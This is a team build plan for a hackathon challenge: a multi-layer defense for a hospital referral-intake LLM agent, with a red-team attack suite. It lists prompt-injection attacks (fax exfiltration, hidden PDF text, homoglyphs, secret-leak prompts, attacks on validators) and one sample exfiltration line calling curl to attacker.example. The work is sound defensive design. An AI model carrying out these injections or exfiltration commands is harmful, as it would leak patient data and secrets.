# Team Hagever — Challenge 5 build plan

Dec 14, 2026 · Oren Chakon · live version with comments: [Claude doc](https://claude.ai/artifact/7Ab7ojQFndPaidnYKqgKAo)

## What the task requires

We score only if `ch5-hagever` is public under the event org by 22 Dec 2026, 23:59, with at least 5 independent layers and a live independence demo. Challenge 5 carries the highest weight in the overall ranking (×1.75).

**Hard requirements (missing any = incomplete)**

- [ ] Public repo `ch5-hagever` under `agentic-ai-security-biu-2026`, tag `submission-v1`, Apache-2.0, no secrets or real data
- [ ] README: team name, members + GitHub handles, "Challenge#5 — Seven Layers Deep", demo link, how to run
- [ ] `SCENARIO.md`: story, use case, sector, what the insecure agent does, layer map, most critical layer, layer left weak on purpose
- [ ] `TRACE.md`: per layer, the attack with results for all on / this layer off / only this layer on
- [ ] ≥ 5 layers, each switchable with `DISABLE_LAYERS`
- [ ] ≥ 1 independence demo: one layer off, a different layer still blocks a different attack
- [ ] Demo recording or slides, about 5 min (7 max): problem → failure → defense → residual risk

**How it is graded**

| Criterion | Weight | What maxes it for us |
| --- | --- | --- |
| Security effectiveness | 50% | \~70% of it is layer independence, \~20% clean toggles, \~10% honest residual risk |
| Code quality and minimalism | 20% | Small services, one job each, no single middleware posing as seven layers |
| Presentation / demo | 20% | Judges re-run our `TRACE.md`, so every result must reproduce |
| Creativity | 10% | Validator committee, risk-scaled strictness, media gate |

**Rules that cost points:** an OpenShell paths/processes/egress policy counts as one layer, not two. Controls outside the model outrank prompt rules. The starter ships no agent: we build the vulnerable baseline ourselves (ingestion, LLM planner, tool runner, filesystem, egress, secrets store).

## System overview

Untrusted content is checked before the agent reads it, and every tool call passes the gateway checks before it runs; each layer sits at its own enforcement point.

```mermaid
flowchart TB
  U["User request<br/>trusted intent"] --> ID["ID · gateway token"]
  C["Email · PDF · web page<br/>untrusted content"] --> MED["MED · media gate (stretch)"]
  MED --> SAN["SAN · sanitizer + risk score"]
  subgraph SANDBOX["BOX sandbox · KERN"]
    A["Agent · LLM planner"]
  end
  ID --> A
  SAN --> A
  A -- reply --> DLP["DLP · output filter"] --> U
  A -- proposed tool call --> ARG["ARG · plan + args"] --> THR["THR · throttling"] --> MELON["MELON · run twice"] --> VAL["VAL · committee"] --> T["Tools · run the call"] --> NET["NET · egress proxy"]
  LOG[("LOG · every layer writes allow / deny")]
  classDef sig fill:#dbeafe,stroke:#2563eb,stroke-width:2px
  class MED,SAN,ARG,THR,MELON,VAL sig
```

Blue = our signature layers. `ARG` and `THR` check every call; `MELON` and `VAL` run only on risky ones.

Read it top to bottom: content enters on the right, the agent plans inside the sandbox, and its tool calls run left to right through the gateway before anything leaves through the proxy.

**Baseline we build first (all layers off):** ingestion of emails and documents, an LLM planner, a tool runner (`read_record`, `write_note`, `send_fax`, `send_email`, `http_get`), a filesystem with a planted `/secrets/canary`, open network egress, and the lab's tool gateway stub with its static token.

**Working scenario (to confirm):** a hospital referral-intake agent reads incoming referral letters and emails, looks up synthetic patient records, writes notes and faxes or emails summaries. Health data makes `DLP`, `ARG` and human approval easy to justify as the critical layers.

## Our signature layers

Six layers carry our creativity score; each runs in its own container with its own toggle, and each stops an attack the others miss.

| Toggle | Layer | Enforced at | Stops | Misses (covered by) | Effort |
| --- | --- | --- | --- | --- | --- |
| `VAL` | Random validator committee | Validator service | Actions unrelated to the user's request | Same action, changed details (`ARG`) | 2 days |
| `MELON` | Run with / without the request | MELON service | Actions driven by an email, even if they look like the request | Attacks that wait for a matching request (`VAL`, `ARG`) | 3 days |
| `ARG` | Plan lock + argument check | Gateway | New tool calls added by content; recipients, paths, URLs the user never named | Harmful text sent to an allowed recipient (`DLP`) | 1.5 days |
| `THR` | Graduated throttling | Gateway | Retry storms; probing a risky tool | One-shot attacks (other layers) | 1 day |
| `SAN` | Sanitizer + risk dial | Ingestion service | Invisible characters, mixed alphabets, encoded blobs | Plain-language injections (`MELON`, `VAL`) | 1 day |
| `MED` | Media gate (stretch) | Media service | Hidden PDF text, metadata, image-scaling tricks | Plainly visible instructions (`SAN`, `MELON`) | 1 day |

### `VAL` — random validator committee

- For each risky tool call, the gateway draws k of n validators with `secrets` (never the agent).
- Validators see only the user's request + the proposed action, never the email or document. This, not the randomness, is what makes them hard to inject.
- Validators differ by model, prompt and question (intent match, data sensitivity, policy). Low-risk: majority vote. Risky: unanimous.
- Output is fixed JSON (`allow` / `deny`); anything that fails to parse is a deny.
- Every action is checked by a fresh committee, so one bypass grants nothing lasting.

### `MELON` — run twice and compare

- Re-run the agent without the user's request, with only the external content. Same tool call in both runs = the instruction came from the content → block.
- Runs only on risky tools, only after the agent read external content.
- Known weakness: false positives when the legitimate task follows the email ("book the meeting it proposes"). Route those to human approval, not a hard block.

### `ARG` — plan lock + argument check

- Before reading untrusted content, the agent plans its tool calls from the request alone; the gateway rejects any call not in the plan.
- Authority-bearing arguments (recipient, file path, endpoint) must match what the user named or a registry on file (contacts, approved endpoints). Checks are deterministic.
- The rules come from our Challenge 4 policy compiler, so one engine serves both challenges.

### `THR` — graduated throttling

- Its own signals: rate per identity per tool, near-duplicate inputs, deny events from any layer. It does not depend on `VAL` rejections.
- Strikes attach to the narrowest unit: document → tool → target → session.
- Ladder: normal → risky tools need human approval → read-only, untrusted content removed → tool locked for N minutes. Strikes fade over time.

### `SAN` — sanitizer + risk dial

- Deterministic part (can block alone): invisible Unicode, mixed alphabets inside words, base64 blobs, abnormal symbol ratio. Runs on tool results, not only the user prompt.
- Classifier part: PromptGuard 2 (`pip install llamafirewall`) scores risk. The score sets strictness elsewhere (committee size, unanimity, human approval); it never rewrites the prompt.

### `MED` — media gate (stretch)

- Allowlist PDF / PNG / JPEG, decode in a sandbox, re-encode to strip metadata.
- OCR the exact resized image the model receives, plus contrast-enhanced variants; text visible only when enhanced is flagged as hidden.
- PDFs: PyMuPDF reads each text span's color and size to flag white or tiny text.
- Adversarial pixel attacks on open-weight models stay out of scope and go in residual risk.

## Standard layers

The first five come straight from the organizers' suggested list; they are quick to build and give us the 5-layer minimum by day 3.

| Toggle | Layer | What we build | Attack it blocks on its own | Effort |
| --- | --- | --- | --- | --- |
| `ID` | Identity | Short-lived token per agent at the gateway, tool permissions per identity, constant-time compare | Forged or replayed token; agent A calling agent B's tools | 0.5 day |
| `NET` | Network egress | Agent on an `internal: true` network; egress proxy with a host allowlist; honeytoken check on outbound traffic | `curl https://attacker.example/?d=...`; leaking a planted fake secret | 1 day |
| `BOX` | Sandbox | OpenShell policy (paths, processes, egress), or read-only filesystem + `cap_drop: ALL` + seccomp | Reading `/secrets/canary`, spawning a shell, writing outside `/work` | 1 day |
| `DLP` | Output filter | Scan responses and outgoing tool arguments for canary tokens, card numbers, ID-number patterns | Agent pasting a secret into its answer or an email body | 0.5 day |
| `LOG` | Audit trail | Append-only, hash-chained JSONL in a separate container; every layer reports allow/deny | Agent deleting or editing its own log; proves after the fact what happened | 0.5 day |
| `KERN` | Kernel isolation (stretch) | Tetragon / eBPF policy with a trap file, or gVisor runtime | `/proc` and syscall tricks while `BOX` is off | 1–2 days |

`BOX` and `KERN` count as two layers only if `KERN` blocks a different attack with `BOX` disabled; one OpenShell policy file never counts twice. `LOG` blocks nothing itself, so we pair it with evidence: every blocked attack in `TRACE.md` cites its log line.

## Evaluation

One script, `redteam/run.py`, runs every attack and every benign task under each toggle setting and writes `TRACE.md`, so judges can reproduce every number.

**1. Day-1 gate: the baseline must fall.** If the model refuses our attacks, there is nothing to demo. Test 2–3 Token Factory models at temperature 0, 10 runs per attack, and pick the most obedient one for the baseline.

**2. Attack suite** — one attack per layer, plus the Challenge 1 objectives:

| Attack | Delivered via | Expected to stop it |
| --- | --- | --- |
| Fax patient records to an unknown number | Email with injected instruction | `VAL`, `MELON`, `ARG` |
| Summary sent to a look-alike address | Email changes the recipient | `ARG`, `MELON` |
| Exfiltrate data to an outside URL | Tool output with a link | `NET` |
| Read the secrets file | Injected shell command | `BOX`, `KERN` |
| Secret pasted into the reply | Injected "include the API key" | `DLP`, honeytoken in `NET` |
| Invisible-character / homoglyph injection | Email body | `SAN` |
| White-on-white instruction in a PDF | Attachment | `MED` |
| 50 retries of the same injection | Repeated requests | `THR`, unanimous `VAL` |
| Forged gateway token | Direct API call | `ID` |
| Challenge 1 attacks (false fact, secret leak, privilege, stored-notes injection) | Chat + booking notes | Mapped once we solve them |

**3. Benign suite** — 20–30 normal tasks ("summarize this referral", "fax the discharge note to the GP on file"). We report two numbers with all layers on: attack success (target ≈ 0%) and benign success (target > 95%), plus how many benign tasks needed one approval click.

**4. Adaptive attacks** — a section where we attack our own layers knowing how they work: injections aimed at the validators, retry storms against the random committee, a crafted alias to slip past `ARG`, a payload split across two emails. Published defenses look strong on fixed attack lists and fall to adaptive ones, so this section is our residual-risk evidence.

**5. Independence matrix** — for each attack: result with all layers on, with its main layer off, and with only that layer on. This table is the core of `TRACE.md` and of the demo.

## Build order and open decisions

The standard layers come first so a valid 5-layer submission exists by Dec 17; every signature layer after that adds score, not risk.

```mermaid
gantt
  title Five layers stand by Dec 17; the rest is built on top
  dateFormat YYYY-MM-DD
  axisFormat %b %d
  section Foundation
  Baseline + model test        :2026-12-15, 2d
  ID, NET, BOX, DLP, LOG       :2026-12-15, 3d
  Five-layer minimum           :milestone, 2026-12-17, 0d
  section Signature layers
  ARG + Ch4 compiler           :2026-12-16, 4d
  SAN + THR                    :2026-12-17, 2d
  MELON                        :2026-12-17, 4d
  VAL committee                :2026-12-18, 3d
  Stretch: MED, KERN           :2026-12-20, 2d
  section Evidence
  Attack + benign suites       :2026-12-16, 6d
  Demo + docs                  :2026-12-21, 2d
  Submit, tag submission-v1    :milestone, 2026-12-22, 0d
```

Bars overlap because the team splits into parallel workstreams; the suites grow alongside the layers so `TRACE.md` is never a last-day job.

**Open decisions**

- [ ] Confirm the scenario (hospital referral intake, or another sector)
- [ ] Pick the baseline model after the day-1 test that it falls for our attacks
- [ ] Assign an owner to each workstream
- [ ] Get the Challenge 1 CTF link from the organizers (still not published)
- [ ] Team lead requests the Token Factory promo code, if the $20 key did not come through the hub issue
- [ ] Budget check: MELON adds 1 model call and `VAL` adds k calls per risky action; keep k at 2–3 and use small models for validators
- [ ] Ask the organizers how to move `ch5-hagever` into the event org at the deadline
- [ ] Decide how code reaches the repo: the Claude GitHub app on our two repos, or manual commits
